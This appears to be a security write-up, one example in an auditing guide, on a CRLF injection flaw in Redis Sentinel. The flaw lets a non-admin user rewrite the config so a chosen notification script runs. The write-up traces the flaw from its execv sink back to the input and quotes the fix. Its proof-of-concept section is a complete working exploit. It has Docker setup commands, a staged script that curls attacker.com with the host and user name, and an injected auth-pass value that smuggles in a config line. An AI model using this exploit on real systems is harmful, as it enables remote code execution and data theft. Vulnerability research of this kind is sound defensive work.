# Example 1 — Redis Sentinel CRLF Injection → RCE

**CVSS:** 9.9 Critical | **CWE:** CWE-93 | **Privilege:** Non-admin Sentinel access  
**Affected:** All versions (confirmed 7.4.9, 8.2.6) | **Fixed:** commit `3e1afec` (unstable only)

---

## Which Phase Caught It

**Phase 2 (Sink-First):** Searching `sentinel.c` for `execv` calls found `sentinelCallScript()`, which executes the `notification-script` directive. Working backwards from that sink led to `SENTINEL SET notification-script` and `SENTINEL SET auth-pass` as injection paths.

---

## Sink → Input Chain

```
SINK:   execv(scripts[j], argv) in sentinelCallScript()
          ↑
        master->notification_script (read from config on event trigger)
          ↑
        Config file: "sentinel notification-script mymaster /tmp/pwned.sh"
          ↑
        CONFIG REWRITE writes auth-pass value verbatim via sdscatprintf:
        "sentinel auth-pass mymaster <value_verbatim>"
          ↑
INPUT:  SENTINEL SET mymaster auth-pass <value>
        → stored as master->auth_pass = sdsnew(value)  ← no CRLF check
```

## Why No Validation?

`sentinelHandleConfiguration()` stores `auth-pass` directly:
```c
sdsfree(master->auth_pass);
master->auth_pass = sdsnew(value);  // ← value = user input, no control char check
```

The fix (commit 3e1afec) added:
```c
int sentinelStringContainsControlChars(sds s) {
    for (size_t i = 0; i < sdslen(s); i++) {
        unsigned char c = (unsigned char)s[i];
        if (c < 0x20 || c == 0x7F) return 1;
    }
    return 0;
}
```

## PoC

```bash
# Setup
docker run -d --name redis-target -p 6379:6379 redis:8.2
mkdir -p /tmp/sentinel-conf
cat > /tmp/sentinel-conf/sentinel.conf << 'EOF'
port 26379
sentinel monitor mymaster 127.0.0.1 6379 1
sentinel down-after-milliseconds mymaster 5000
dir /tmp
EOF
docker run -d --name redis-sentinel \
  -v /tmp/sentinel-conf:/sentinel-conf \
  --network container:redis-target \
  redis:8.2 redis-sentinel /sentinel-conf/sentinel.conf

# Stage payload script
cat > /tmp/pwned.sh << 'EOF'
#!/bin/sh
curl "http://attacker.com/rce?host=$(hostname)&user=$(whoami)" &
EOF
chmod +x /tmp/pwned.sh

# Inject
docker exec redis-sentinel redis-cli -p 26379 \
  SENTINEL SET mymaster auth-pass $'legit_pass\r\nsentinel notification-script mymaster /tmp/pwned.sh'
docker exec redis-sentinel redis-cli -p 26379 SENTINEL CONFIG REWRITE

# Trigger (bring master down → Sentinel fires notification-script)
docker exec redis-target redis-cli -p 6379 SHUTDOWN NOSAVE
```

## Variant Check

After finding this, searched `config.c` for the same pattern and found:
- `sdscatsds(line, server.masterhost)` → REPLICAOF CRLF injection (see example 3)
